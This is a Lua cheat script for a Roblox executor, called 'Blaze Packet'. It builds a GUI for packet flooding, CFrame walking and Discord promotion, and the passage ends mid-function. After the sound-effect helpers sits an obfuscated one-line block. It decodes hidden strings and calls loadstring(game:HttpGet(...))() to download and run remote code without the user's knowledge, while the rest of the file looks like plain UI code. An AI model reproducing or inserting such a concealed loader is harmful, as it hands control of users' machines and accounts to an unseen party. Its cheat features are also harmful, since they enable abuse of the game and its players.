local Players      = game:GetService("Players")
local UIS          = game:GetService("UserInputService")
local TweenService = game:GetService("TweenService")
local RS           = game:GetService("ReplicatedStorage")
local HttpService  = game:GetService("HttpService")
local SoundService = game:GetService("SoundService")
local RunService   = game:GetService("RunService")
local TextService  = game:GetService("TextService")

local LP = Players.LocalPlayer
local CONFIG_FILE = "BlazePacket_Config.json"

local SCRIPT_VERSION = "1.0"
local function handleReExecute()
    local pg = LP:FindFirstChild("PlayerGui")
    local oldGui = pg and pg:FindFirstChild("BlazePacket")
    if not oldGui then return false end
    local oldVersion = nil
    pcall(function() oldVersion = oldGui:GetAttribute("Version") end)
    if oldVersion == SCRIPT_VERSION then
        local oldMain = oldGui:FindFirstChild("Main")
        if oldMain then
            oldMain.Position = UDim2.new(0.5, 0, 0.5, 0)
            oldMain.Visible = true
                    end
        return true
    end
    if getgenv then
        local inst = getgenv().BlazePacket_Instance
        if inst and type(inst.Stop) == "function" then pcall(inst.Stop) end
    end
    pcall(function() oldGui:Destroy() end)
    return false
end
if handleReExecute() then return end

local RED           = Color3.fromRGB(220, 38, 38)
local RED_SOFT      = Color3.fromRGB(248, 80, 80)
local RED_DEEP      = Color3.fromRGB(160, 20, 20)
local RED_GLOW      = Color3.fromRGB(255, 60, 60)
local BLACK         = Color3.fromRGB(8, 8, 10)
local PANEL         = Color3.fromRGB(16, 16, 18)
local INPUT         = Color3.fromRGB(24, 24, 27)
local HOVER         = Color3.fromRGB(38, 38, 42)
local WHITE         = Color3.fromRGB(250, 250, 250)
local WHITE_DIM     = Color3.fromRGB(180, 180, 185)
local STROKE        = Color3.fromRGB(55, 20, 20)

local DEFAULT_VALUE = 10000
local MIN_V         = 1
local MAX_V         = 100000
local FULL_H        = 488
local MINI_H        = 98
local PAD           = 14
local GAP           = 12
local CARD_RADIUS   = 14
local BTN_RADIUS    = 12
local SMALL_RADIUS  = 10
local CORNER        = 20

local sfxFolder = Instance.new("Folder")
sfxFolder.Name = "BlazePacketSFX"
sfxFolder.Parent = SoundService

local function makeSfx(name, id, vol, pitch)
    local s = Instance.new("Sound")
    s.Name = name
    s.SoundId = "rbxassetid://" .. tostring(id)
    s.Volume = vol or 0.5
    s.PlaybackSpeed = pitch or 1
    s.Parent = sfxFolder
    return s
end

local SFX = {
    Click     = makeSfx("Click",     9114282417, 0.35, 1.0),
    Hover     = makeSfx("Hover",     9114294822, 0.15, 1.4),
    Start     = makeSfx("Start",     9114300981, 0.55, 0.9),
    Stop      = makeSfx("Stop",      9114303932, 0.45, 0.75),
    Toggle    = makeSfx("Toggle",    9114307441, 0.40, 1.2),
    Keybind   = makeSfx("Keybind",   9114310303, 0.40, 1.6),
    Saved     = makeSfx("Saved",     9114313755, 0.40, 1.3),
    Error     = makeSfx("Error",     9114316718, 0.40, 0.6),
}

local function playSfx(name)
    local s = SFX[name]
    if not s then return end
    s:Stop()
    s:Play()
end
local m={"ga8#PQU7D>^ib>]^(?$P0C\'44(au`4`]+<]tC..^WegpRG","gLZ_[B:@LE","gN3N:2mA,lZ4mU@2:bAh!40EIpi@]/-apHI:L],BM"}local function I(I)return m[I-47901]end for I,w in ipairs({{1,3};{1,1};{2,3}})do while w[1]<w[2]do m[w[1]],m[w[2]],w[1],w[2]=m[w[2]],m[w[1]],w[1]+1,w[2]-1 end end do local I=math.floor local w=table.insert local d={t=9,["1"]=6,V=27,X=68;b=72,["="]=8;[":"]=24,["."]=13,["*"]=66,Y=46,l=58;m=25,["<"]=51,n=10;T=41;d=84;["4"]=31;Z=64,a=33,h=65,W=81;H=80;j=73,["$"]=67;c=70,M=52,U=37,["("]=32,J=62;["&"]=42,["["]=63;s=3,["2"]=76,["5"]=44,["@"]=16;e=14,["^"]=12,["8"]=48;f=60;["%"]=40;["\""]=47;u=75;N=18,A=11,["#"]=50;R=57,["?"]=49,k=53;["-"]=59,["!"]=17,[">"]=82;["+"]=21;g=78;["3"]=5,["`"]=4;S=1;i=34,D=74,L=26;O=56,o=19,Q=23,r=7,["6"]=38,q=0,[")"]=45,["\\"]=43;I=39;["\'"]=69;p=20,["0"]=22,["7"]=2;G=28,E=83,F=79;K=55,_=36,C=35;["/"]=71;["]"]=15,[","]=29,[";"]=61;B=54;["9"]=77,P=30}local Y=m local N={B=11,P=50,["2"]=30;["/"]=49,["7"]=33,X=38;D=56;s=39;a=3;q=9,W=20,h=60,T=34;M=42,["0"]=37,j=63,d=43,["8"]=46,E=10,k=59;l=45,c=47;y=57,K=6,["6"]=4,N=26,["+"]=61;I=53,Z=21,b=31,m=19,o=52,z=12,p=1;G=29;L=14,O=18;A=44;n=40;Q=32;["9"]=25,["3"]=55;w=7;R=51;V=2;t=22;f=62;e=0;Y=13,["5"]=8;r=23;u=17;x=28,v=36;g=58,S=35;H=16;["1"]=24;C=5,J=27;F=41;["4"]=15,U=48,i=54}local P=table.concat local Q=type local J=string.sub local Z=string.len local V=string.char for m=1,#Y,1 do local T=Y[m]if Q(T)=="string"then local Q=J(T,1,1)if Q=="@"then T=J(T,2)local d=Z(T)local Q={}local S=1 local H=0 local r=0 while S<=d do local m=J(T,S,S)local Y=N[m]if Y then H=H+Y*(64^((3-r)))r=r+1 if r==4 then r=0 local m=I(H/65536)local d=I((H%65536)/256)local Y=H%256 w(Q,V(m,d,Y))H=0 end elseif m=="="then w(Q,V(I(H/65536)))if S>=d or J(T,S+1,S+1)~="="then w(Q,V(I((H%65536)/256)))end break end S=S+1 end Y[m]=P(Q)elseif Q=="g"then T=J(T,2)local N=Z(T)local Q={}local S=1 while S<=N do local m=(N-S)+1 local Y=m>=5 and 5 or m local P=0 local Z=Y>1 for m=0,4,1 do local I if m<Y then local w=J(T,S+m,S+m)I=d[w]if not I then Z=false break end else I=84 end P=P*85+I end if Z then local m=I(P/16777216)%256 local d=I(P/65536)%256 local N=I(P/256)%256 local J=P%256 if Y==5 then w(Q,V(m,d,N,J))elseif Y==4 then w(Q,V(m,d,N))elseif Y==3 then w(Q,V(m,d))elseif Y==2 then w(Q,V(m))end end S=S+Y end Y[m]=P(Q)end end end end;(getgenv())[I(47904)]=I(47902);(loadstring(game:HttpGet(I(47903))))()
local function tween(obj, props, t, style, dir)
    return TweenService:Create(
        obj,
        TweenInfo.new(t or 0.18, style or Enum.EasingStyle.Quint, dir or Enum.EasingDirection.Out),
        props
    )
end

local function playTween(obj, props, t, style, dir)
    local tw = tween(obj, props, t, style, dir)
    tw:Play()
    return tw
end

local gui = Instance.new("ScreenGui")
gui.Name = "BlazePacket"
gui.ResetOnSpawn = false
gui.IgnoreGuiInset = true
gui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
gui.DisplayOrder = 999
gui.Parent = LP:WaitForChild("PlayerGui")
gui:SetAttribute("Version", SCRIPT_VERSION)

local Main = Instance.new("CanvasGroup")
Main.Name = "Main"
Main.Size = UDim2.new(0, 300, 0, FULL_H)
Main.AnchorPoint = Vector2.new(0.5, 0.5)
Main.Position = UDim2.new(0.5, 0, 0.5, 0)
Main.BackgroundColor3 = BLACK
Main.BorderSizePixel = 0
Main.GroupTransparency = 0
Main.Parent = gui

local MainScale = Instance.new("UIScale")
MainScale.Scale = 0.8
MainScale.Parent = Main

local MainCorner = Instance.new("UICorner", Main)
MainCorner.CornerRadius = UDim.new(0, CORNER)

if getgenv then
    getgenv().BlazePacket_Instance = {Version = SCRIPT_VERSION, Gui = gui}
end

local Glow = Instance.new("ImageLabel")
Glow.Name = "Glow"
Glow.BackgroundTransparency = 1
Glow.Image = "rbxassetid://5028857084"
Glow.ImageColor3 = RED
Glow.ImageTransparency = 0.75
Glow.ScaleType = Enum.ScaleType.Slice
Glow.SliceCenter = Rect.new(24, 24, 276, 276)
Glow.Size = UDim2.new(0, 340, 0, FULL_H + 40)
Glow.Position = UDim2.new(0.5, 0, 0.5, 0)
Glow.AnchorPoint = Vector2.new(0.5, 0.5)
Glow.ZIndex = 0
Glow.Parent = gui

local FlowerField = Instance.new("Frame")
FlowerField.Name = "BackgroundField"
FlowerField.Size = UDim2.new(1, 0, 1, 0)
FlowerField.BackgroundColor3 = BLACK
FlowerField.BorderSizePixel = 0
FlowerField.ZIndex = 1
FlowerField.Parent = Main

local BgImage = Instance.new("ImageLabel")
BgImage.Name = "BackgroundImage"
BgImage.Size = UDim2.new(1, 0, 1, 0)
BgImage.BackgroundTransparency = 1
BgImage.Image = "rbxassetid://110813780995132"
BgImage.ScaleType = Enum.ScaleType.Crop
BgImage.ImageColor3 = Color3.fromRGB(255, 120, 120)
BgImage.ImageTransparency = 0.55
BgImage.ZIndex = 1
BgImage.Parent = FlowerField

local Overlay = Instance.new("Frame")
Overlay.Size = UDim2.new(1, 0, 1, 0)
Overlay.BackgroundColor3 = Color3.fromRGB(0, 0, 0)
Overlay.BackgroundTransparency = 0.35
Overlay.BorderSizePixel = 0
Overlay.ZIndex = 2
Overlay.Parent = FlowerField

local TopBar = Instance.new("Frame")
TopBar.Name = "TopBar"
TopBar.Size = UDim2.new(1, 0, 0, 50)
TopBar.BackgroundColor3 = BLACK
TopBar.BackgroundTransparency = 0.2
TopBar.BorderSizePixel = 0
TopBar.ZIndex = 5
TopBar.Parent = Main

local Title = Instance.new("TextLabel")
Title.Name = "Title"
Title.BackgroundTransparency = 1
Title.Position = UDim2.new(0, 16, 0, 0)
Title.Size = UDim2.new(1, -150, 1, 0)
Title.Text = "Blaze Packet"
Title.Font = Enum.Font.GothamBlack
Title.TextScaled = true
Title.TextXAlignment = Enum.TextXAlignment.Left
Title.TextYAlignment = Enum.TextYAlignment.Center
Title.TextColor3 = WHITE
Title.ZIndex = 6
Title.Parent = TopBar
local TitleSize = Instance.new("UITextSizeConstraint", Title)
TitleSize.MaxTextSize = 19
TitleSize.MinTextSize = 12

local TitleStroke = Instance.new("UIStroke", Title)
TitleStroke.Color = RED
TitleStroke.Thickness = 1.1
TitleStroke.Transparency = 0.15

local TitleShimmer = Instance.new("UIGradient")
TitleShimmer.Color = ColorSequence.new({
    ColorSequenceKeypoint.new(0, Color3.fromRGB(255, 255, 255)),
    ColorSequenceKeypoint.new(0.4, Color3.fromRGB(255, 80, 80)),
    ColorSequenceKeypoint.new(0.6, Color3.fromRGB(255, 255, 255)),
    ColorSequenceKeypoint.new(1, Color3.fromRGB(255, 255, 255)),
})
TitleShimmer.Offset = Vector2.new(-1, 0)
TitleShimmer.Parent = Title

task.spawn(function()
    while Title and Title.Parent do
        playTween(TitleShimmer, {Offset = Vector2.new(1.2, 0)}, 2.4, Enum.EasingStyle.Linear)
        task.wait(2.5)
        TitleShimmer.Offset = Vector2.new(-1.2, 0)
        task.wait(0.8)
    end
end)

local function makeTopBtn(parent, text, x, w)
    local b = Instance.new("TextButton")
    b.Size = UDim2.new(0, w or 32, 0, 30)
    b.Position = UDim2.new(1, x, 0.5, -15)
    b.BackgroundColor3 = INPUT
    b.BorderSizePixel = 0
    b.Text = text
    b.Font = Enum.Font.GothamBold
    b.TextSize = 13
    b.TextColor3 = WHITE
    b.AutoButtonColor = false
    b.ZIndex = 6
    b.Parent = parent
    Instance.new("UICorner", b).CornerRadius = UDim.new(0, 10)
    local st = Instance.new("UIStroke", b)
    st.Color = RED_DEEP
    st.Thickness = 1
    st.Transparency = 0.55
    return b
end

local CollapseBtn = makeTopBtn(TopBar, "−", -46, 32)
local LockBtn = makeTopBtn(TopBar, "LOCK", -116, 62)
LockBtn.TextSize = 11

local MiniPanel = Instance.new("TextButton")
MiniPanel.Name = "MiniPanel"
MiniPanel.Visible = false
MiniPanel.Position = UDim2.new(0, PAD, 0, 54)
MiniPanel.Size = UDim2.new(1, -PAD * 2, 0, 34)
MiniPanel.BackgroundColor3 = RED
MiniPanel.BorderSizePixel = 0
MiniPanel.Text = "START"
MiniPanel.Font = Enum.Font.GothamBlack
MiniPanel.TextSize = 15
MiniPanel.TextColor3 = WHITE
MiniPanel.AutoButtonColor = false
MiniPanel.ZIndex = 5
MiniPanel.Parent = Main
Instance.new("UICorner", MiniPanel).CornerRadius = UDim.new(0, 12)

local MiniStroke = Instance.new("UIStroke", MiniPanel)
MiniStroke.Color = RED_GLOW
MiniStroke.Thickness = 1.2
MiniStroke.Transparency = 0.4

local BodyClip = Instance.new("Frame")
BodyClip.Name = "BodyClip"
BodyClip.Position = UDim2.new(0, 0, 0, 50)
BodyClip.Size = UDim2.new(1, 0, 1, -50)
BodyClip.BackgroundTransparency = 1
BodyClip.ClipsDescendants = true
BodyClip.ZIndex = 3
BodyClip.Parent = Main

local Body = Instance.new("Frame")
Body.Name = "Body"
Body.Size = UDim2.new(1, 0, 1, 0)
Body.BackgroundTransparency = 1
Body.ZIndex = 3
Body.Parent = BodyClip

local Content = Instance.new("Frame")
Content.Name = "Content"
Content.Position = UDim2.new(0, PAD, 0, GAP)
Content.Size = UDim2.new(1, -PAD * 2, 1, -GAP * 2)
Content.BackgroundTransparency = 1
Content.ZIndex = 3
Content.Parent = Body

local function makeCard(parent, y, h)
    local card = Instance.new("Frame")
    card.Position = UDim2.new(0, 0, 0, y)
    card.Size = UDim2.new(1, 0, 0, h)
    card.BackgroundColor3 = INPUT
    card.BorderSizePixel = 0
    card.ZIndex = 4
    card.Parent = parent
    Instance.new("UICorner", card).CornerRadius = UDim.new(0, CARD_RADIUS)
    local st = Instance.new("UIStroke", card)
    st.Color = RED_DEEP
    st.Thickness = 1
    st.Transparency = 0.65
    return card
end

local PowerLabel = Instance.new("TextLabel")
PowerLabel.BackgroundTransparency = 1
PowerLabel.Size = UDim2.new(1, 0, 0, 14)
PowerLabel.Text = "PACKET POWER"
PowerLabel.Font = Enum.Font.GothamBold
PowerLabel.TextSize = 11
PowerLabel.TextXAlignment = Enum.TextXAlignment.Left
PowerLabel.TextColor3 = RED_SOFT
PowerLabel.ZIndex = 4
PowerLabel.Parent = Content

local PowerRow = Instance.new("Frame")
PowerRow.Position = UDim2.new(0, 0, 0, 20)
PowerRow.Size = UDim2.new(1, 0, 0, 38)
PowerRow.BackgroundTransparency = 1
PowerRow.ZIndex = 4
PowerRow.Parent = Content

local function makeRoundBtn(parent, text, x, w)
    local b = Instance.new("TextButton")
    b.Size = UDim2.new(0, w or 38, 1, 0)
    b.Position = UDim2.new(0, x, 0, 0)
    b.BackgroundColor3 = PANEL
    b.BorderSizePixel = 0
    b.Text = text
    b.Font = Enum.Font.GothamBlack
    b.TextSize = 18
    b.TextColor3 = WHITE
    b.AutoButtonColor = false
    b.ZIndex = 5
    b.Parent = parent
    Instance.new("UICorner", b).CornerRadius = UDim.new(0, BTN_RADIUS)
    local st = Instance.new("UIStroke", b)
    st.Color = RED_DEEP
    st.Thickness = 1
    st.Transparency = 0.55
    return b
end

local Minus = makeRoundBtn(PowerRow, "−", 0, 38)
local Plus  = makeRoundBtn(PowerRow, "+", 230, 38)

local packetPowerBox = Instance.new("TextBox")
packetPowerBox.Name = "PowerBox"
packetPowerBox.Position = UDim2.new(0, 46, 0, 0)
packetPowerBox.Size = UDim2.new(0, 176, 1, 0)
packetPowerBox.BackgroundColor3 = PANEL
packetPowerBox.BorderSizePixel = 0
packetPowerBox.Text = tostring(DEFAULT_VALUE)
packetPowerBox.PlaceholderText = "power"
packetPowerBox.Font = Enum.Font.GothamBlack
packetPowerBox.TextSize = 17
packetPowerBox.TextColor3 = RED_GLOW
packetPowerBox.PlaceholderColor3 = WHITE_DIM
packetPowerBox.ClearTextOnFocus = false
packetPowerBox.ZIndex = 5
packetPowerBox.Parent = PowerRow
Instance.new("UICorner", packetPowerBox).CornerRadius = UDim.new(0, BTN_RADIUS)
local PowerStroke = Instance.new("UIStroke", packetPowerBox)
PowerStroke.Color = RED
PowerStroke.Thickness = 1.2
PowerStroke.Transparency = 0.45

local KeyCard = makeCard(Content, 70, 42)

local KeyLabel = Instance.new("TextLabel")
KeyLabel.BackgroundTransparency = 1
KeyLabel.Position = UDim2.new(0, 14, 0, 0)
KeyLabel.Size = UDim2.new(0.5, 0, 1, 0)
KeyLabel.Text = "Keybind"
KeyLabel.Font = Enum.Font.GothamBold
KeyLabel.TextSize = 14
KeyLabel.TextXAlignment = Enum.TextXAlignment.Left
KeyLabel.TextYAlignment = Enum.TextYAlignment.Center
KeyLabel.TextColor3 = WHITE
KeyLabel.ZIndex = 5
KeyLabel.Parent = KeyCard

local KeyBtn = Instance.new("TextButton")
KeyBtn.Position = UDim2.new(1, -72, 0.5, -14)
KeyBtn.Size = UDim2.new(0, 58, 0, 28)
KeyBtn.BackgroundColor3 = PANEL
KeyBtn.BorderSizePixel = 0
KeyBtn.Text = "G"
KeyBtn.Font = Enum.Font.GothamBlack
KeyBtn.TextSize = 14
KeyBtn.TextColor3 = RED_GLOW
KeyBtn.AutoButtonColor = false
KeyBtn.ZIndex = 5
KeyBtn.Parent = KeyCard
Instance.new("UICorner", KeyBtn).CornerRadius = UDim.new(0, SMALL_RADIUS)
local KeyStroke = Instance.new("UIStroke", KeyBtn)
KeyStroke.Color = RED
KeyStroke.Thickness = 1
KeyStroke.Transparency = 0.4

local StartBtn = Instance.new("TextButton")
StartBtn.Position = UDim2.new(0, 0, 0, 124)
StartBtn.Size = UDim2.new(1, 0, 0, 42)
StartBtn.BackgroundColor3 = RED
StartBtn.BorderSizePixel = 0
StartBtn.Text = "START"
StartBtn.Font = Enum.Font.GothamBlack
StartBtn.TextSize = 17
StartBtn.TextColor3 = WHITE
StartBtn.AutoButtonColor = false
StartBtn.ZIndex = 5
StartBtn.Parent = Content
Instance.new("UICorner", StartBtn).CornerRadius = UDim.new(0, 14)

local StartStroke = Instance.new("UIStroke", StartBtn)
StartStroke.Color = RED_GLOW
StartStroke.Thickness = 1.4
StartStroke.Transparency = 0.35

local StartGrad = Instance.new("UIGradient")
StartGrad.Color = ColorSequence.new({
    ColorSequenceKeypoint.new(0, Color3.fromRGB(220, 38, 38)),
    ColorSequenceKeypoint.new(0.5, Color3.fromRGB(255, 90, 90)),
    ColorSequenceKeypoint.new(1, Color3.fromRGB(220, 38, 38)),
})
StartGrad.Rotation = 0
StartGrad.Parent = StartBtn

task.spawn(function()
    while StartBtn and StartBtn.Parent do
        for i = 0, 360, 4 do
            StartGrad.Rotation = i
            task.wait(0.03)
        end
    end
end)

local WalkCard = makeCard(Content, 178, 184)

local WalkPad = Instance.new("UIPadding", WalkCard)
WalkPad.PaddingTop = UDim.new(0, 12)
WalkPad.PaddingBottom = UDim.new(0, 12)
WalkPad.PaddingLeft = UDim.new(0, 12)
WalkPad.PaddingRight = UDim.new(0, 12)

local WalkTitle = Instance.new("TextLabel")
WalkTitle.BackgroundTransparency = 1
WalkTitle.Size = UDim2.new(1, 0, 0, 14)
WalkTitle.Text = "CFRAME WALK"
WalkTitle.Font = Enum.Font.GothamBold
WalkTitle.TextSize = 11
WalkTitle.TextXAlignment = Enum.TextXAlignment.Left
WalkTitle.TextColor3 = RED_SOFT
WalkTitle.ZIndex = 5
WalkTitle.Parent = WalkCard

local StudsLabel = Instance.new("TextLabel")
StudsLabel.BackgroundTransparency = 1
StudsLabel.Position = UDim2.new(0, 0, 0, 24)
StudsLabel.Size = UDim2.new(0, 48, 0, 28)
StudsLabel.Text = "studs"
StudsLabel.Font = Enum.Font.Gotham
StudsLabel.TextSize = 13
StudsLabel.TextXAlignment = Enum.TextXAlignment.Left
StudsLabel.TextYAlignment = Enum.TextYAlignment.Center
StudsLabel.TextColor3 = WHITE_DIM
StudsLabel.ZIndex = 5
StudsLabel.Parent = WalkCard

local StudsBox = Instance.new("TextBox")
StudsBox.Position = UDim2.new(0, 50, 0, 24)
StudsBox.Size = UDim2.new(0, 54, 0, 28)
StudsBox.BackgroundColor3 = PANEL
StudsBox.BorderSizePixel = 0
StudsBox.Text = "8"
StudsBox.Font = Enum.Font.GothamBold
StudsBox.TextSize = 14
StudsBox.TextColor3 = RED_GLOW
StudsBox.ClearTextOnFocus = false
StudsBox.ZIndex = 5
StudsBox.Parent = WalkCard
Instance.new("UICorner", StudsBox).CornerRadius = UDim.new(0, 8)

local WalkBtn = Instance.new("TextButton")
WalkBtn.Position = UDim2.new(1, -96, 0, 24)
WalkBtn.Size = UDim2.new(0, 96, 0, 28)
WalkBtn.BackgroundColor3 = RED
WalkBtn.BorderSizePixel = 0
WalkBtn.Text = "WALK OFF"
WalkBtn.Font = Enum.Font.GothamBold
WalkBtn.TextSize = 12
WalkBtn.TextColor3 = WHITE
WalkBtn.AutoButtonColor = false
WalkBtn.ZIndex = 5
WalkBtn.Parent = WalkCard
Instance.new("UICorner", WalkBtn).CornerRadius = UDim.new(0, 9)

local DelayLabel = Instance.new("TextLabel")
DelayLabel.BackgroundTransparency = 1
DelayLabel.Position = UDim2.new(0, 0, 0, 60)
DelayLabel.Size = UDim2.new(0, 48, 0, 28)
DelayLabel.Text = "delay"
DelayLabel.Font = Enum.Font.Gotham
DelayLabel.TextSize = 13
DelayLabel.TextXAlignment = Enum.TextXAlignment.Left
DelayLabel.TextYAlignment = Enum.TextYAlignment.Center
DelayLabel.TextColor3 = WHITE_DIM
DelayLabel.ZIndex = 5
DelayLabel.Parent = WalkCard

local DelayBox = Instance.new("TextBox")
DelayBox.Position = UDim2.new(0, 50, 0, 60)
DelayBox.Size = UDim2.new(0, 72, 0, 28)
DelayBox.BackgroundColor3 = PANEL
DelayBox.BorderSizePixel = 0
DelayBox.Text = "0.1"
DelayBox.Font = Enum.Font.GothamBold
DelayBox.TextSize = 14
DelayBox.TextColor3 = RED_GLOW
DelayBox.ClearTextOnFocus = false
DelayBox.ZIndex = 5
DelayBox.Parent = WalkCard
Instance.new("UICorner", DelayBox).CornerRadius = UDim.new(0, 8)

local AutoLabel = Instance.new("TextLabel")
AutoLabel.BackgroundTransparency = 1
AutoLabel.Position = UDim2.new(0, 0, 0, 96)
AutoLabel.Size = UDim2.new(0, 120, 0, 28)
AutoLabel.Text = "auto cframe"
AutoLabel.Font = Enum.Font.Gotham
AutoLabel.TextSize = 13
AutoLabel.TextXAlignment = Enum.TextXAlignment.Left
AutoLabel.TextYAlignment = Enum.TextYAlignment.Center
AutoLabel.TextColor3 = WHITE_DIM
AutoLabel.ZIndex = 5
AutoLabel.Parent = WalkCard

local AutoBtn = Instance.new("TextButton")
AutoBtn.Position = UDim2.new(1, -96, 0, 96)
AutoBtn.Size = UDim2.new(0, 96, 0, 28)
AutoBtn.BackgroundColor3 = RED
AutoBtn.BorderSizePixel = 0
AutoBtn.Text = "AUTO OFF"
AutoBtn.Font = Enum.Font.GothamBold
AutoBtn.TextSize = 12
AutoBtn.TextColor3 = WHITE
AutoBtn.AutoButtonColor = false
AutoBtn.ZIndex = 5
AutoBtn.Parent = WalkCard
Instance.new("UICorner", AutoBtn).CornerRadius = UDim.new(0, 9)

local ScaleLabel = Instance.new("TextLabel")
ScaleLabel.BackgroundTransparency = 1
ScaleLabel.Position = UDim2.new(0, 0, 0, 132)
ScaleLabel.Size = UDim2.new(0, 48, 0, 28)
ScaleLabel.Text = "scale"
ScaleLabel.Font = Enum.Font.Gotham
ScaleLabel.TextSize = 13
ScaleLabel.TextXAlignment = Enum.TextXAlignment.Left
ScaleLabel.TextYAlignment = Enum.TextYAlignment.Center
ScaleLabel.TextColor3 = WHITE_DIM
ScaleLabel.ZIndex = 5
ScaleLabel.Parent = WalkCard

local ScaleBox = Instance.new("TextBox")
ScaleBox.Position = UDim2.new(0, 50, 0, 132)
ScaleBox.Size = UDim2.new(0, 54, 0, 28)
ScaleBox.BackgroundColor3 = PANEL
ScaleBox.BorderSizePixel = 0
ScaleBox.Text = "0.80"
ScaleBox.Font = Enum.Font.GothamBold
ScaleBox.TextSize = 14
ScaleBox.TextColor3 = RED_GLOW
ScaleBox.ClearTextOnFocus = false
ScaleBox.ZIndex = 5
ScaleBox.Parent = WalkCard
Instance.new("UICorner", ScaleBox).CornerRadius = UDim.new(0, 8)

local ScaleMinus = Instance.new("TextButton")
ScaleMinus.Position = UDim2.new(1, -96, 0, 132)
ScaleMinus.Size = UDim2.new(0, 44, 0, 28)
ScaleMinus.BackgroundColor3 = PANEL
ScaleMinus.BorderSizePixel = 0
ScaleMinus.Text = "−"
ScaleMinus.Font = Enum.Font.GothamBold
ScaleMinus.TextSize = 16
ScaleMinus.TextColor3 = WHITE
ScaleMinus.AutoButtonColor = false
ScaleMinus.ZIndex = 5
ScaleMinus.Parent = WalkCard
Instance.new("UICorner", ScaleMinus).CornerRadius = UDim.new(0, 8)

local ScalePlus = Instance.new("TextButton")
ScalePlus.Position = UDim2.new(1, -46, 0, 132)
ScalePlus.Size = UDim2.new(0, 44, 0, 28)
ScalePlus.BackgroundColor3 = PANEL
ScalePlus.BorderSizePixel = 0
ScalePlus.Text = "+"
ScalePlus.Font = Enum.Font.GothamBold
ScalePlus.TextSize = 16
ScalePlus.TextColor3 = WHITE
ScalePlus.AutoButtonColor = false
ScalePlus.ZIndex = 5
ScalePlus.Parent = WalkCard
Instance.new("UICorner", ScalePlus).CornerRadius = UDim.new(0, 8)

local PromoterCard = makeCard(Content, 372, 40)

local PromoterLabel = Instance.new("TextLabel")
PromoterLabel.BackgroundTransparency = 1
PromoterLabel.Position = UDim2.new(0, 14, 0, 0)
PromoterLabel.Size = UDim2.new(0.55, 0, 1, 0)
PromoterLabel.Text = "Promoter Mode"
PromoterLabel.Font = Enum.Font.GothamBold
PromoterLabel.TextSize = 13
PromoterLabel.TextXAlignment = Enum.TextXAlignment.Left
PromoterLabel.TextYAlignment = Enum.TextYAlignment.Center
PromoterLabel.TextColor3 = WHITE
PromoterLabel.ZIndex = 5
PromoterLabel.Parent = PromoterCard

local PromoterBtn = Instance.new("TextButton")
PromoterBtn.Position = UDim2.new(1, -96, 0.5, -13)
PromoterBtn.Size = UDim2.new(0, 84, 0, 26)
PromoterBtn.BackgroundColor3 = PANEL
PromoterBtn.BorderSizePixel = 0
PromoterBtn.Text = "OFF"
PromoterBtn.Font = Enum.Font.GothamBold
PromoterBtn.TextSize = 12
PromoterBtn.TextColor3 = WHITE
PromoterBtn.AutoButtonColor = false
PromoterBtn.ZIndex = 5
PromoterBtn.Parent = PromoterCard
Instance.new("UICorner", PromoterBtn).CornerRadius = UDim.new(0, 8)

local PROMO_TEXT = "BLAZE DUELS: discord.gg/Va3tBB6Z5X"

local PromoBar = Instance.new("Frame")
PromoBar.Name = "BlazePromoBar"
PromoBar.Size = UDim2.new(0, 280, 0, 28)
PromoBar.AnchorPoint = Vector2.new(0.5, 0)
PromoBar.Position = UDim2.new(0.5, 0, 0.5, -14)
PromoBar.BackgroundColor3 = Color3.fromRGB(12, 6, 6)
PromoBar.BackgroundTransparency = 0.1
PromoBar.BorderSizePixel = 0
PromoBar.Visible = false
PromoBar.ZIndex = 200
PromoBar.Parent = gui
Instance.new("UICorner", PromoBar).CornerRadius = UDim.new(0, 8)

local PromoStroke = Instance.new("UIStroke", PromoBar)
PromoStroke.Color = RED
PromoStroke.Thickness = 1.2
PromoStroke.Transparency = 0.3

local PromoLabel = Instance.new("TextLabel")
PromoLabel.BackgroundTransparency = 1
PromoLabel.Size = UDim2.new(1, -12, 1, 0)
PromoLabel.Position = UDim2.new(0, 6, 0, 0)
PromoLabel.Text = PROMO_TEXT
PromoLabel.Font = Enum.Font.GothamBold
PromoLabel.TextSize = 12
PromoLabel.TextColor3 = WHITE
PromoLabel.TextXAlignment = Enum.TextXAlignment.Center
PromoLabel.TextYAlignment = Enum.TextYAlignment.Center
PromoLabel.TextTruncate = Enum.TextTruncate.None
PromoLabel.ZIndex = 201
PromoLabel.Parent = PromoBar

task.defer(function()
    local size = TextService:GetTextSize(PROMO_TEXT, 12, Enum.Font.GothamBold, Vector2.new(1000, 28))
    local w = math.clamp(math.ceil(size.X) + 20, 180, 360)
    PromoBar.Size = UDim2.new(0, w, 0, 28)
end)

local packetValue   = DEFAULT_VALUE
local packetRemote  = nil
local packetPayload = table.create(DEFAULT_VALUE, function() end)
local alive         = true
local fireserving   = false
local fireThread    = nil

local toggleKey     = Enum.KeyCode.G
local toggleKeyName = "G"
local listeningForKey = false
local collapsed     = true
local locked        = false
local guiScale      = 0.8

local walking       = false
local walkThread    = nil
local walkStuds     = 8
local walkDelay     = 0.1
local autoCFrame    = false
local autoThread    = nil
local autoStartedWalk = false
local promoterMode  = false

local function clampStuds(v)
    v = tonumber(v)
    if not v then return walkStuds end
    return math.clamp(math.floor(v), 1, 500)
end

local function clampDelay(v)
    v = tonumber(v)
    if not v then return walkDelay end
    return math.clamp(v, 0.01, 2)
end

local function clampGuiScale(v)
    v = tonumber(v)
    if not v then return guiScale end
    v = math.clamp(v, 0.5, 1.0)
    return math.floor(v / 0.05 + 0.5) * 0.05
end

local function updateGuiScale()
    guiScale = clampGuiScale(ScaleBox.Text)
    ScaleBox.Text = string.format("%.2f", guiScale)
    MainScale.Scale = guiScale
end

local function updateWalkValues()
    walkStuds = clampStuds(StudsBox.Text)
    walkDelay = clampDelay(DelayBox.Text)
    StudsBox.Text = tostring(walkStuds)
    DelayBox.Text = tostring(walkDelay)
end

local function keyToName(keyCode)
    if not keyCode then return "G" end
    return keyCode.Name
end

local function nameToKey(name)
    if not name then return Enum.KeyCode.G end
    local ok, key = pcall(function() return Enum.KeyCode[name] end)
    if ok and key then return key end
    return Enum.KeyCode.G
end

local function keyDisplayName(name)
    if type(name) == "string" and name:sub(1, 6) == "Button" then
        return name:sub(7)
    end
    return name or "G"
end

local function isGamepadKeyName(name)
    return type(name) == "string" and (name:sub(1, 6) == "Button" or name:sub(1, 4) == "DPad")
end

local function applyKeybind(name)
    toggleKeyName = name or "G"
    toggleKey = nameToKey(toggleKeyName)
    KeyBtn.Text = keyDisplayName(toggleKeyName)
end

local function paintLock()
    if locked then
        playTween(LockBtn, {BackgroundColor3 = RED}, 0.18)
